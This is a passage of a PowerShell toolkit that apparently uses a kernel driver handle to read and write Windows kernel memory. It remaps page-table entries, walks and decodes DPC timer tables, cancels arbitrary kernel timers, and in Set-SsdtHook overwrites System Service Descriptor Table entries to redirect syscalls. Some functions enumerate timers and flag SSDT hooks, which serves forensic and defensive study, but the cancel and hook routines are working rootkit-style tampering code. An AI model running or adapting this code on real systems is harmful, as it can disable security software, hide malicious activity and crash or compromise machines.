            Write-Warning ("[Unbind] NtFreeVirtualMemory failed: 0x{0:X8}" -f $freeStatus)
        }
    }
    else {
        # ----- Manual: re-map PTE, write back, flush, free ---------
        $ptePA       = $BindResult.PtePA
        $originalPTE = $BindResult.OriginalPTE

        # Re-map PTE physical address into user space
        $mapResult  = Map-PhysicalMemoryView -Handle $Handle `
            -PhysicalAddress $ptePA -Size 8
        $ptePointer = $mapResult.MappedUserAddress

        if ($null -eq $ptePointer -or $ptePointer -eq [IntPtr]::Zero -or $ptePointer -eq 0) {
            Write-Warning "[Unbind] FAILED to re-map PTE - original mapping NOT restored!"
            $KHNtApi::VirtualFree($BaseVA, [IntPtr]::Zero, $MEM_RELEASE) | Out-Null
            return
        }

        # Write back original PTE
        [Marshal]::WriteInt64([IntPtr]$ptePointer, [Int64]$originalPTE)

        $verifyPTE = [Int64][Marshal]::ReadInt64([IntPtr]$ptePointer)
        if ($verifyPTE -ne $originalPTE) {
            Write-Warning "[Unbind]   PTE verify mismatch! Expected 0x$($originalPTE.ToString('X16')), got 0x$($verifyPTE.ToString('X16'))"
        }

        # Unmap PTE view
        Unmap-PhysicalMemoryView -Handle $Handle -MappedUserAddress $ptePointer | Out-Null

        # Flush TLB
        try {
            $flushAddr = Resolve-SymbolRva -FunctionName KeFlushSingleTb
            $ntMod     = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
            if ($flushAddr -and $flushAddr -ne 0) {
                Invoke-KernelFunctionAtVa `
                    -Handle $Handle `
                    -FunctionVA ([Int64]$ntMod.ImageBase + $flushAddr) `
                    -Args @($userVA) | Out-Null
            } else {
                Write-Warning "[Unbind]   KeFlushSingleTb not found - TLB not explicitly flushed"
            }
        } catch {
            Write-Warning "[Unbind]   TLB flush failed: $_"
        }

        # Free user buffer
        $KHNtApi::VirtualFree($BaseVA, [IntPtr]::Zero, $MEM_RELEASE) | Out-Null
    }
}
#endregion
#region Timer
function Resolve-KTimerDpcPtr {
    param(
        [Parameter(Mandatory)][byte[]]$TimerBytes,
        [Parameter(Mandatory)][int]$DpcOffset,
        [Parameter(Mandatory)][Int64]$TimerVA,
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$NtBase
    )

    if ($null -eq $script:WaitKeysInitialized) {
        $script:WaitKeysInitialized = $true
        [UInt64]$script:CachedWaitAlways = 0L
        [UInt64]$script:CachedWaitNever  = 0L

        $syms = Resolve-SymbolRva -FunctionName @('KiWaitAlways', 'KiWaitNever')
        if ($null -ne $syms -and $syms['KiWaitAlways'] -gt 0) {
            $b = Read-KernelSafe -Handle $Handle -VA ($NtBase + $syms['KiWaitAlways']) -Size 8
            if ($null -ne $b) {
                [byte[]]$waArr = @($b) | ForEach-Object { [byte]$_ }
                if ($waArr.Length -ge 8) {
                    $script:CachedWaitAlways = [BitConverter]::ToUInt64($waArr, 0)
                }
            }
        }
        if ($null -ne $syms -and $syms['KiWaitNever'] -gt 0) {
            $b = Read-KernelSafe -Handle $Handle -VA ($NtBase + $syms['KiWaitNever']) -Size 8
            if ($null -ne $b) {
                [byte[]]$wnArr = @($b) | ForEach-Object { [byte]$_ }
                if ($wnArr.Length -ge 8) {
                    $script:CachedWaitNever = [BitConverter]::ToUInt64($wnArr, 0)
                }
            }
        }
    }

    $rawSigned = [BitConverter]::ToInt64($TimerBytes, $DpcOffset)
    $rawU64    = [BitConverter]::ToUInt64([BitConverter]::GetBytes($rawSigned), 0)
    if ($rawU64 -eq 0L) { return 0L }
    if ((($rawU64 -shr 47) -band 0x1FFFFL) -eq 0x1FFFFL) { return $rawSigned }

    $timerU64 = [BitConverter]::ToUInt64([BitConverter]::GetBytes($TimerVA), 0)
    $rot      = [int]($script:CachedWaitNever -band 63L)
    $s1       = $rawU64 -bxor $script:CachedWaitNever
    $s2       = if ($rot -eq 0) { $s1 } else { ($s1 -shl $rot) -bor ($s1 -shr (64 - $rot)) }
    $s3       = $s2 -bxor $timerU64
    $beBytes  = [BitConverter]::GetBytes($s3)
    [Array]::Reverse($beBytes)
    $s4       = [BitConverter]::ToUInt64($beBytes, 0)
    $decoded  = $s4 -bxor $script:CachedWaitAlways

    return [BitConverter]::ToInt64([BitConverter]::GetBytes($decoded), 0)
}
function Inspect-DpcTimerBlock {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$DpcVA
    )

    function Get-U64 {
        param([byte[]]$Buf, [int]$Off)
        [byte[]]$s = $Buf[$Off..($Off + 7)]
        return [BitConverter]::ToUInt64($s, 0)
    }

    function Get-U32 {
        param([byte[]]$Buf, [int]$Off)
        [byte[]]$s = $Buf[$Off..($Off + 3)]
        return [BitConverter]::ToUInt32($s, 0)
    }

    $raw = Read-KernelSafe -Handle $Handle -VA $DpcVA -Size 512
    if ($null -eq $raw) {
        Write-Warning "Failed to read 512 bytes at 0x$("{0:X16}" -f $DpcVA)."
        return
    }
    [byte[]]$b = @($raw) | ForEach-Object { [byte]$_ }

    $dpcType    = $b[0]
    $dpcImp     = $b[1]
    $dpcNum     = $b[2]
    $defRoutine = Get-U64 $b 0x18
    $defContext = Get-U64 $b 0x20

    # Paired _KTIMER immediately after 64-byte _KDPC (+0x40)
    $tDueTime   = Get-U64 $b (0x40 + 0x18)
    $tFlink     = Get-U64 $b (0x40 + 0x20)
    $tBlink     = Get-U64 $b (0x40 + 0x28)
    $tDpcEnc    = Get-U64 $b (0x40 + 0x30)
    $tPeriod    = Get-U32 $b (0x40 + 0x3C)

    # Check sibling _KDPC at +0x198
    $sibType    = $b[0x198]
    $sibNum     = $b[0x19A]
    $sibContext = Get-U64 $b (0x198 + 0x20)

    [PSCustomObject]@{
        DpcVA            = "0x{0:X16}" -f ([BitConverter]::ToUInt64([BitConverter]::GetBytes($DpcVA), 0))
        DpcTypeNumImp    = "0x{0:X2} / {1} / {2}" -f $dpcType, $dpcNum, $dpcImp
        DeferredRoutine  = "0x{0:X16}" -f $defRoutine
        DeferredContext  = "0x{0:X16}" -f $defContext
        TimerDueTime     = "0x{0:X16}" -f $tDueTime
        TimerPeriodMs    = $tPeriod
        TimerFlink       = "0x{0:X16}" -f $tFlink
        TimerBlink       = "0x{0:X16}" -f $tBlink
        EncodedDpcAt0x70 = "0x{0:X16}" -f $tDpcEnc
        SiblingAt0x198   = if ($sibType -eq 0x13) { "KDPC (Num={0}, Ctx=0x{1:X})" -f $sibNum, $sibContext } else { "None (0x{0:X2})" -f $sibType }
    }
}
function Enum-KernelTimer {
    <#
    .SYNOPSIS
        Enumerates or cancels per-processor DPC timers from the kernel timer table.
    .DESCRIPTION
        Enum-KernelTimer                                   -> list all active DPC timers across all processors
        Enum-KernelTimer -Cancel -TimerVA <addr>           -> cancel a specific timer via KeCancelTimer
    .PARAMETER Handle
        Handle to KernelHelper device.
    .PARAMETER Cancel
        Switch to cancel a timer.
    .PARAMETER TimerVA
        Virtual address of the KTIMER to cancel (required with -Cancel).
    .EXAMPLE
        Enum-KernelTimer -Handle $hDevice
        Enum-KernelTimer -Handle $hDevice -Cancel -TimerVA 0xFFFFF80012345678
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)]
        [IntPtr]$Handle,
        [switch]$Cancel,
        [Int64]$TimerVA = 0
    )

    if ($Cancel -and $TimerVA -eq 0) {
        Write-Error "Cancel requires -TimerVA <address>."
        return
    }

    # --- Constants from PDB ---
    # KPRCB.TimerTable offset
    $KPRCB_TimerTable           = 0x3940

    # _KTIMER_TABLE layout (sizeof 16920)
    # TimerExpiry:  offset 0,     PVOID[64]  = 512 bytes
    # TimerEntries: offset 512,   _KTIMER_TABLE_ENTRY[256]  (each 64 bytes padded)
    $KTIMER_TABLE_Entries       = 512
    $KTIMER_TABLE_ENTRY_Size    = 64     # sizeof from PDB array layout: 16384/256 = 64
    $KTIMER_TABLE_ENTRY_Count   = 256

    # _KTIMER_TABLE_ENTRY layout
    # Lock:  offset 0  (UINT64)
    # Entry: offset 8  (LIST_ENTRY - Flink/Blink, 16 bytes)
    # Time:  offset 24 (LARGE_INTEGER, 8 bytes)
    $ENTRY_ListEntry            = 8

    # _KTIMER layout (sizeof 64)
    # Header:        offset 0  (DISPATCHER_HEADER, 24 bytes)
    # DueTime:       offset 24 (LARGE_INTEGER)
    # TimerListEntry: offset 32 (LIST_ENTRY)
    # Dpc:           offset 48 (KDPC*)
    # Processor:     offset 56 (USHORT)
    # TimerType:     offset 58 (USHORT)
    # Period:        offset 60 (LONG)
    $KTIMER_DueTime             = 24
    $KTIMER_TimerListEntry      = 32
    $KTIMER_Dpc                 = 48
    $KTIMER_Processor           = 56
    $KTIMER_TimerType           = 58
    $KTIMER_Period              = 60

    # _KDPC layout (sizeof 64)
    # DeferredRoutine: offset 24
    # DeferredContext: offset 32
    $KDPC_DeferredRoutine       = 24
    $KDPC_DeferredContext       = 32

    $osVersion = [System.Environment]::OSVersion.Version
    if ($osVersion.Build -ge 22000) {
        # Win11+
        $KPRCB_TimerTable        = 0x4100
        $KTIMER_TABLE_ENTRY_Size = 32
        $KTIMER_TABLE_ENTRY_Count = 512
    }

    # --- Get ntoskrnl base ---
    $ntInfo = Get-KernelModuleInfo -Handle $Handle -ModuleName "ntoskrnl.exe"
    $ntBase = $ntInfo.ImageBase

    # --- Build Module list for VA->Module resolution ---
    $ModuleList = Get-KernelModuleList -Handle $Handle

    # --- Cancel mode ---
    if ($Cancel) {
        # Resolve KeCancelTimer via PDB symbol
        $keCancelRva = Resolve-SymbolRva -FunctionName KeCancelTimer
        if ($null -eq $keCancelRva -or $keCancelRva -le 0) {
            Write-Error "PDB symbol 'KeCancelTimer' not found."
            return
        }
        $keCancelVA = $ntBase + $keCancelRva

        Write-Host "[*] Calling KeCancelTimer(0x$("{0:X}" -f $TimerVA))..." -ForegroundColor Yellow
        $resLt = Invoke-KernelFunctionAtVa -Handle $Handle -FunctionVA $keCancelVA -Args @($TimerVA)
        if ($resLt.Status.NTStatus -eq 0) {
            $cancelled = if ($resLt.ReturnValue -ne 0) { "was active (now cancelled)" } else { "was not active" }
            Write-Host "[+] KeCancelTimer returned: timer $cancelled" -ForegroundColor Green
        } else {
            Write-Error "KeCancelTimer call failed with status 0x$("{0:X}" -f $resLt.Status)"
        }
        return
    }

    # --- Enumerate mode ---

    # Resolve both symbols in one call via PDB
    $symbols = Resolve-SymbolRva -FunctionName @('KiProcessorBlock','KeNumberProcessors')
    if ($null -eq $symbols -or $null -eq $symbols['KiProcessorBlock'] -or $null -eq $symbols['KeNumberProcessors']) {
        Write-Error "PDB symbol resolution failed for KiProcessorBlock / KeNumberProcessors."
        return
    }
    $kiProcBlockVA = $ntBase + $symbols['KiProcessorBlock']
    $keNumProcVA   = $ntBase + $symbols['KeNumberProcessors']

    # Read processor count (KeNumberProcessors is a CCHAR / byte)
    $numProcBytes = Read-KernelSafe -Handle $Handle -VA $keNumProcVA -Size 4
    if ($null -eq $numProcBytes) {
        Write-Error "Failed to read KeNumberProcessors."
        return
    }
    $numProcessors = [int]$numProcBytes[0]
    if ($numProcessors -le 0 -or $numProcessors -gt 256) {
        Write-Error "Invalid processor count: $numProcessors"
        return
    }

    Write-Host "[*] Enumerating DPC timers across $numProcessors processor(s)..." -ForegroundColor Cyan

    $resLts = @()
    $totalTimers = 0

    for ($proc = 0; $proc -lt $numProcessors; $proc++) {
        $kprcbVA = Read-KernelInt64Safe -Handle $Handle -VA ($kiProcBlockVA + $proc * 8)
        if ($kprcbVA -eq 0) { continue }

        $timerTableVA = $kprcbVA + $KPRCB_TimerTable

        # Walk 256 timer table entries (buckets)
        for ($bucket = 0; $bucket -lt $KTIMER_TABLE_ENTRY_Count; $bucket++) {
            $entryVA = $timerTableVA + $KTIMER_TABLE_Entries + ($bucket * $KTIMER_TABLE_ENTRY_Size)

            # Read the LIST_ENTRY (Flink, Blink) at entryVA + $ENTRY_ListEntry
            $listHeadVA = $entryVA + $ENTRY_ListEntry
            # Read Flink pointer directly
            $flink = Read-KernelInt64Safe -Handle $Handle -VA $listHeadVA

            # Empty bucket: Flink points back to itself
            if ($flink -eq $listHeadVA -or $flink -eq 0) { continue }

            # Walk the doubly-linked list
            $currentLink = $flink
            $safetyLimit = 512  # prevent infinite loops on corrupt lists

            while ($currentLink -ne $listHeadVA -and $currentLink -ne 0 -and $safetyLimit -gt 0) {
                $safetyLimit--

                # currentLink points to KTIMER.TimerListEntry
                # KTIMER base = currentLink - $KTIMER_TimerListEntry
                $timerVA = $currentLink - $KTIMER_TimerListEntry

                # Read the fLl KTIMER struct (64 bytes)
                $timerBytes = Read-KernelSafe -Handle $Handle -VA $timerVA -Size 64
                if ($null -eq $timerBytes) { break }

                # Extract KTIMER fields
                $dueTime     = [BitConverter]::ToInt64($timerBytes, $KTIMER_DueTime)

                $dpcPtr      = Resolve-KTimerDpcPtr -TimerBytes $timerBytes -DpcOffset $KTIMER_Dpc -TimerVA $timerVA -Handle $Handle -NtBase $ntBase
                $processor   = [BitConverter]::ToUInt16($timerBytes, $KTIMER_Processor)
                $timerType   = [BitConverter]::ToUInt16($timerBytes, $KTIMER_TimerType)
                $period      = [BitConverter]::ToUInt32($timerBytes, $KTIMER_Period)

                # Follow the next link (Flink of TimerListEntry)
                $nextLink    = [BitConverter]::ToInt64($timerBytes, $KTIMER_TimerListEntry)

                # Resolve DPC info
                $deferredRoutine = 0L
                $deferredContext = 0L
                $dpcModuleName   = "No DPC"

                if ($dpcPtr -ne 0) {
                    $dpcBytes = Read-KernelSafe -Handle $Handle -VA $dpcPtr -Size 64
                    if ($null -ne $dpcBytes) {
                        $deferredRoutine = [BitConverter]::ToInt64($dpcBytes, $KDPC_DeferredRoutine)
                        $deferredContext = [BitConverter]::ToInt64($dpcBytes, $KDPC_DeferredContext)
                        $dpcModuleName   = Resolve-VaToModule -VA $deferredRoutine -Modules $ModuleList
                    } else {
                        $dpcModuleName = "read-failed"
                    }
                }

                $totalTimers++
                $resLts += [PSCustomObject]@{
                    Processor       = $proc
                    Bucket          = $bucket
                    TimerVA         = "0x{0:X}" -f $timerVA
                    DpcVA           = "0x{0:X}" -f $dpcPtr
                    DeferredRoutine = "0x{0:X}" -f $deferredRoutine
                    Module          = $dpcModuleName
                    Period          = $period
                    DueTime         = "0x{0:X}" -f $dueTime
                    TimerType       = $timerType
                    DeferredContext = "0x{0:X}" -f $deferredContext
                }

                $currentLink = $nextLink
            }
        }
    }

    Write-Host "[+] Found $totalTimers active DPC timer(s) across $numProcessors processor(s)." -ForegroundColor Green
    return $resLts
}
#endregion
#region SSDT
Function Set-SsdtHook {
    param (
        [Parameter(Mandatory, ParameterSetName = 'Hook')]
        [IntPtr]$Handle,

        [Parameter(ParameterSetName = 'Hook')]
        [string]$Hook = "NtCreateProfile",

        [Parameter(ParameterSetName = 'Hook')]
        [string]$FuncName,

        [Parameter(ParameterSetName = 'Hook')]
        [Int64]$FuncRVA = 0L,

        [Parameter(ParameterSetName = 'Hook')]
        [int]$Index = 0,

        [Parameter(ParameterSetName = 'Hook')]
        [ValidateSet('Auto', 'Export', 'Symbol')]
        [string]$Resolve = 'Auto',

        [Parameter(Mandatory, ParameterSetName = 'Remove')]
        [switch]$Remove,

        [Parameter(Mandatory, ParameterSetName = 'Remove')]
        [PSCustomObject]$Context
    )

    $GetSystemBootId = {
        $ts = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
        return $ts.ToUniversalTime().ToString("yyyyMMddHHmmss")
    }
    $GetRecoveryState = {
        $file   = Join-Path $env:TEMP 'ssdt_recovery.json'
        $Result = [PSCustomObject]@{ RecoverFlag = $false; Value = $null }

        if (-not (Test-Path $file)) { return $Result }

        try {
            $j = Get-Content $file -Raw | ConvertFrom-Json
            if ($j.BootId -eq (& $GetSystemBootId) -and
                $j.Status -ne 'Succeed' -and $null -ne $j.Value) {
                $Result.RecoverFlag = $true
                $Result.Value       = $j.Value
            }
            elseif ($j.BootId -ne (& $GetSystemBootId)) {
                Remove-Item $file -Force -ErrorAction SilentlyContinue
            }
        } catch { }

        return $Result
    }
    $SetRecoveryState = {
        param (
            [object]$Value  = $null,
            [ValidateSet("Pending", "Succeed", "Failed")]
            [string]$Status = "Pending"
        )
        $file = Join-Path $env:TEMP 'ssdt_recovery.json'

        $obj = @{ BootId = & $GetSystemBootId; Status = $Status }
        if ($null -ne $Value) { $obj.Value = "$Value" }

        $obj | ConvertTo-Json -Compress | Set-Content $file -Force
    }

    if ($Remove) {

        if (-not $Context.Hooked) {
            Write-Warning "Hook already removed."
            return
        }

        try {
            [Marshal]::WriteInt32(
                $Context.MapObj.Pointer, [Int32]$Context.EntryValue
            )
        }
        catch {
            Write-Warning "Failed to restore original SSDT value: $_"
        }

        try {
            UnMap-KernelAddress -BindResult $Context.MapObj
        }
        catch {
            Write-Warning "Failed to unbind PTE mapping: $_"
        }

        & $SetRecoveryState -Status "Succeed"
        $Context.Hooked = $false
        return
    }

    $ntMod      = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
    $KernelBase = [Int64]$ntMod.ImageBase

    if ($KernelBase -eq 0) {
        throw "Failed to retrieve ntoskrnl base address."
    }

    $TableRVA = Resolve-SymbolRva -FunctionName KeServiceDescriptorTable

    $SysCallData = Resolve-ExportAddress -DllName ntdll.dll -FunctionName $Hook |
        Select-Object -ExpandProperty Bytes
    # Validate syscall stub: must start with  4C 8B D1 B8 (mov r10,rcx; mov eax,imm32)
    if ($SysCallData[0] -ne 0x4C -or $SysCallData[1] -ne 0x8B -or 
        $SysCallData[2] -ne 0xD1 -or $SysCallData[3] -ne 0xB8) {
        $actual = ($SysCallData[0..7] | ForEach-Object { $_.ToString('X2') }) -join ' '
        throw "ntdll!$Hook is hooked or not a valid syscall stub. Expected: 4C 8B D1 B8, Got: $actual"
    }
    $SysCallVal  = [System.BitConverter]::ToInt32($SysCallData, 4)

    $ServiceBase  = Read-KernelInt64Safe -Handle $Handle -VA ($KernelBase + $TableRVA)
    $EntryAddress = $ServiceBase + ($SysCallVal * 4)

    $entryBytes   = Read-KernelSafe -Handle $Handle -VA $EntryAddress -Size 4
    $EntryValue   = [System.BitConverter]::ToInt32($entryBytes, 0)

    $StackParams = if ($Index -gt 4) { $Index - 4 } else { 0 }

    if ($FuncRVA -eq 0L) {
        if ([string]::IsNullOrEmpty($FuncName)) {
            throw "Either -FuncName or -FuncRVA must be provided."
        }

        switch ($Resolve) {
            'Export' {
                $FuncRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName $FuncName |
                    Select-Object -ExpandProperty RVA
                if ($null -eq $FuncRVA -or $FuncRVA -eq 0) {
                    throw "Export not found: ntoskrnl!$FuncName"
                }
            }
            'Symbol' {
                $FuncRVA = Resolve-SymbolRva -FunctionName $FuncName
                if ($null -eq $FuncRVA -or $FuncRVA -eq 0) {
                    throw "Symbol not found: $FuncName"
                }
            }
            'Auto' {
                try {
                    $FuncRVA = Resolve-SymbolRva -FunctionName $FuncName
                } catch {}

                if ($null -eq $FuncRVA -or $FuncRVA -eq 0) {
                    try {
                        $FuncRVA = Resolve-ExportAddress -DllName ntoskrnl.exe -FunctionName $FuncName |
                            Select-Object -ExpandProperty RVA
                    } catch {}
                }

                if ($null -eq $FuncRVA -or $FuncRVA -eq 0) {
                    throw "Failed to resolve '$FuncName' via Export or Symbol."
                }
            }
        }
    }

    if ($null -eq $FuncRVA -or ($FuncRVA -eq 0 -and [string]::IsNullOrEmpty($FuncName))) {
        throw "Failed to resolve RVA (Function='$FuncName', FuncRVA=$FuncRVA)"
    }

    $ServiceTableRVA = $ServiceBase - $KernelBase
    $NewOffset       = (($FuncRVA - $ServiceTableRVA) -shl 4) -bor $StackParams

    if ($NewOffset -lt [int32]::MinValue -or $NewOffset -gt [int32]::MaxValue) {
        throw "Value out of range: Calculated offset ($NewOffset) exceeds 32-bit signed integer limits."
    }

    $State = (& $GetRecoveryState)
    if ($State.RecoverFlag) {
        Write-Warning "EntryValue ($EntryValue) recovered from previous crash"
        $EntryValue = [Int32]::Parse($State.Value)
    }
    & $SetRecoveryState -Value $EntryValue -Status "Pending"

    $MapObj = $null
    try {
        $mapObj = Map-KernelAddress -Handle $Handle `
            -TargetVA $EntryAddress -Kernel

        if ($null -eq $MapObj -or -not $MapObj.MappedSuccessfully) {
            throw "Map-KernelAddress failed for SSDT entry at 0x$($EntryAddress.ToString('X16'))"
        }

        [Marshal]::WriteInt32(
            $MapObj.Pointer, [Int32]$NewOffset
        )
    }
    catch {
        if ($null -ne $MapObj) {
            try { UnMap-KernelAddress -BindResult $MapObj } catch { }
        }
        & $SetRecoveryState -Status "Failed"
        throw
    }

    return [PSCustomObject]@{
        MapObj       = $MapObj
        EntryValue   = $EntryValue
        EntryAddress = $EntryAddress
        Handle       = $Handle
        Hook         = $Hook
        SysCallVal   = $SysCallVal
        Hooked       = $true
    }
}
function Get-SyscallMap {
    <#
    .SYNOPSIS
        Builds a hashtable mapping syscall index - Nt* function name.
    .DESCRIPTION
        Reads ntdll.dll (or win32u.dll with -Shadow) from disk using the same
        PE parsing approach as Resolve-ExportAddress. Enumerates all Nt* exports,
        reads the stub bytes at each function RVA, validates the syscall pattern
        (4C 8B D1 B8), and extracts the syscall number.

        Returns @{ [int]SyscallIndex = [string]FunctionName }
    .PARAMETER Shadow
        Parse win32u.dll instead of ntdll.dll (for Shadow SSDT names).
        Shadow syscall numbers encode as 0x1xxx - the table index is (number & 0xFFF).
    .EXAMPLE
        $map = Get-SyscallMap
        $map[0]   # - 'NtAccessCheck'
    .EXAMPLE
        $shadowMap = Get-SyscallMap -Shadow
        $shadowMap[0]   # - 'NtUserGetThreadState'
    #>
    [CmdletBinding()]
    param(
        [switch]$Shadow,
        [string]$Filter
    )

    $DllName = if ($Shadow) { 'win32u.dll' } else { 'ntdll.dll' }
    $DllPath = Join-Path $env:windir "System32\$DllName"

    if (-not (Test-Path $DllPath)) {
        Write-Warning "$DllPath not found."
        return @{}
    }

    # --- Read PE from disk (same approach as Resolve-ExportAddress) ---
    $FileByteArray = [System.IO.File]::ReadAllBytes($DllPath)
    $PinHandle = [GCHandle]::Alloc($FileByteArray, 'Pinned')
    $PEBase    = $PinHandle.AddrOfPinnedObject()

    function Convert-RVAToFileOffset([int]$Rva, [PSObject[]]$SectionHeaders) {
        foreach ($Section in $SectionHeaders) {
            if ($Rva -ge $Section.VirtualAddress -and $Rva -lt ($Section.VirtualAddress + $Section.VirtualSize)) {
                return $Rva - $Section.VirtualAddress + $Section.PointerToRawData
            }
        }
        return $Rva
    }

    try {
        $DosHeader = [Marshal]::PtrToStructure($PEBase, [Type][PE+_IMAGE_DOS_HEADER])
        $PtrNtHdr  = [IntPtr]($PEBase.ToInt64() + $DosHeader.e_lfanew)

        $NtHeader32   = [Marshal]::PtrToStructure($PtrNtHdr, [Type][PE+_IMAGE_NT_HEADERS32])
        $Architecture = $NtHeader32.FileHeader.Machine.ToString()

        $NtHdrType = if ($Architecture -eq 'AMD64') { [PE+_IMAGE_NT_HEADERS64] }
                     elseif ($Architecture -eq 'I386') { [PE+_IMAGE_NT_HEADERS32] }
                     else { Write-Warning "Unsupported arch: $Architecture"; return @{} }

        $NtHeader    = [Marshal]::PtrToStructure($PtrNtHdr, [Type]$NtHdrType)
        $NumSections = $NtHeader.FileHeader.NumberOfSections

        $PtrSection = [IntPtr]($PtrNtHdr.ToInt64() + [Marshal]::SizeOf([Type]$NtHdrType))
        $Sections   = New-Object PSObject[]($NumSections)
        for ($s = 0; $s -lt $NumSections; $s++) {
            $Sections[$s] = [Marshal]::PtrToStructure(
                [IntPtr]($PtrSection.ToInt64() + ($s * [Marshal]::SizeOf([Type][PE+_IMAGE_SECTION_HEADER]))),
                [Type][PE+_IMAGE_SECTION_HEADER]
            )
        }

        $ExportDirRVA  = $NtHeader.OptionalHeader.DataDirectory[0].VirtualAddress
        $ExportDirSize = $NtHeader.OptionalHeader.DataDirectory[0].Size

        if ($ExportDirRVA -eq 0) {
            Write-Warning "$DllName has no export directory."
            return @{}
        }

        $ExportDirOffset = Convert-RVAToFileOffset -Rva $ExportDirRVA -SectionHeaders $Sections
        $ExportDir = [Marshal]::PtrToStructure(
            [IntPtr]($PEBase.ToInt64() + $ExportDirOffset),
            [Type][PE+_IMAGE_EXPORT_DIRECTORY]
        )

        $NamesOffset    = Convert-RVAToFileOffset -Rva $ExportDir.AddressOfNames        -SectionHeaders $Sections
        $OrdinalsOffset = Convert-RVAToFileOffset -Rva $ExportDir.AddressOfNameOrdinals -SectionHeaders $Sections
        $FuncsOffset    = Convert-RVAToFileOffset -Rva $ExportDir.AddressOfFunctions    -SectionHeaders $Sections

        $map = @{}

        for ($i = 0; $i -lt $ExportDir.NumberOfNames; $i++) {

            $nameRVA    = [Marshal]::ReadInt32([IntPtr]($PEBase.ToInt64() + $NamesOffset + ($i * 4)))
            $nameOffset = Convert-RVAToFileOffset -Rva $nameRVA -SectionHeaders $Sections
            $name       = [Marshal]::PtrToStringAnsi([IntPtr]($PEBase.ToInt64() + $nameOffset))

            # Only Nt* exports (skip Zw* duplicates from ntdll)
            if ($name -notlike 'Nt*') { continue }

            # Resolve function RVA via ordinal
            $ordinal = [Marshal]::ReadInt16([IntPtr]($PEBase.ToInt64() + $OrdinalsOffset + ($i * 2)))
            $funcRVA = [Marshal]::ReadInt32([IntPtr]($PEBase.ToInt64() + $FuncsOffset + ($ordinal * 4)))

            # Skip forwarded exports
            if ($funcRVA -ge $ExportDirRVA -and $funcRVA -lt ($ExportDirRVA + $ExportDirSize)) { continue }

            # Read stub bytes from the file byte array
            $off = Convert-RVAToFileOffset -Rva $funcRVA -SectionHeaders $Sections
            if (($off + 8) -ge $FileByteArray.Length) { continue }

            # Validate syscall stub:  4C 8B D1 B8 xx xx xx xx
            #   mov r10, rcx  |  mov eax, <syscall_number>
            if ($FileByteArray[$off]     -ne 0x4C -or
                $FileByteArray[$off + 1] -ne 0x8B -or
                $FileByteArray[$off + 2] -ne 0xD1 -or
                $FileByteArray[$off + 3] -ne 0xB8) { continue }

            # Extract syscall number (DWORD at stub offset +4)
            $syscallNum = [BitConverter]::ToInt32($FileByteArray, $off + 4)

            # Shadow syscalls are 0x1xxx - the table index is the lower 12 bits
            $index = if ($Shadow) { $syscallNum -band 0xFFF } else { $syscallNum }

            $map[$index] = $name

            if (![string]::IsNullOrEmpty($Filter) -and $Filter -eq $name) {
              return $syscallNum
            }
        }

        if (![string]::IsNullOrEmpty($Filter)) {
          return -1
        }

        Write-Verbose ("{0}: {1} Nt* syscall stubs mapped" -f $DllName, $map.Count)
        return $map
    }
    finally {
        $PinHandle.Free()
    }
}
function Enum-SsdtTable {
    <#
    .SYNOPSIS
        Enumerates the SSDT (System Service Descriptor Table) - ntoskrnl service table.
    .DESCRIPTION
        Resolves KeServiceDescriptorTable via PDB symbol, walks all entries,
        decodes each (relative offset >> 4 for function RVA, low 4 bits = stack param count),
        resolves each function VA to its owning kernel module, and flags entries
        pointing outside ntoskrnl.exe (potential hooks).
    .PARAMETER Handle
        Open driver handle from Get-DriverHandle.
    .PARAMETER MaxEntries
        Maximum number of entries to walk. Default 512 (Windows typically has ~470).
    .PARAMETER HooksOnly
        Only return entries that point outside ntoskrnl.exe.
    .EXAMPLE
        Enum-SsdtTable -Handle $handle
        Enum-SsdtTable -Handle $handle -HooksOnly
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [int]$MaxEntries = 512,
        [switch]$HooksOnly
    )

    Assert-KernelHandle $Handle

    # --- Resolve ntoskrnl base ---
    $ntInfo     = Get-KernelModuleInfo -Handle $Handle -ModuleName 'ntoskrnl.exe'
    $KernelBase = [Int64]$ntInfo.ImageBase

    if ($KernelBase -eq 0) {
        throw "Failed to retrieve ntoskrnl base address."
    }

    # --- Resolve KeServiceDescriptorTable via PDB ---
    $TableRVA = Resolve-SymbolRva -FunctionName KeServiceDescriptorTable
    if ($null -eq $TableRVA -or $TableRVA -le 0) {
        throw "PDB symbol 'KeServiceDescriptorTable' not found."
    }

    # --- Read the ServiceTable base pointer (first QWORD of the descriptor) ---
    $ServiceBase = Read-KernelInt64Safe -Handle $Handle -VA ($KernelBase + $TableRVA)
    if ($ServiceBase -eq 0) {
        throw "Failed to read ServiceTable base from KeServiceDescriptorTable."
    }

    # --- Read the entry count (DWORD at offset +0x10 in the descriptor) ---
    # Descriptor layout: [QWORD ServiceTable] [QWORD CounterTable] [DWORD NumberOfServices] [QWORD ArgumentTable]
    # Offset +0x10 = NumberOfServices
    $countBytes = Read-KernelSafe -Handle $Handle -VA ($KernelBase + $TableRVA + 0x10) -Size 4
    $EntryCount = if ($null -ne $countBytes) {
        [BitConverter]::ToInt32($countBytes, 0)
    } else { $MaxEntries }

    $EntryCount = [Math]::Min($EntryCount, $MaxEntries)

    Write-Verbose ("SSDT Base: 0x{0:X16}  Entries: {1}" -f $ServiceBase, $EntryCount)

    # --- Build module list for VA->module resolution ---
    $moduleList = Get-KernelModuleList -Handle $Handle

    # --- Read all entries in one block (each entry = 4 bytes) ---
    $blockSize  = $EntryCount * 4
    $blockBytes = Read-KernelSafe -Handle $Handle -VA $ServiceBase -Size $blockSize

    if ($null -eq $blockBytes) {
        throw "Failed to read SSDT entries at 0x$("{0:X}" -f $ServiceBase)"
    }

    $results = [System.Collections.Generic.List[PSCustomObject]]::new($EntryCount)

    for ($i = 0; $i -lt $EntryCount; $i++) {
        $encoded = [BitConverter]::ToInt32($blockBytes, $i * 4)

        # Decode: upper 28 bits = signed relative offset, low 4 bits = stack param count
        $relOffset   = $encoded -shr 4
        $stackParams = $encoded -band 0xF

        # Absolute VA = ServiceBase + relOffset
        $funcVA  = $ServiceBase + $relOffset
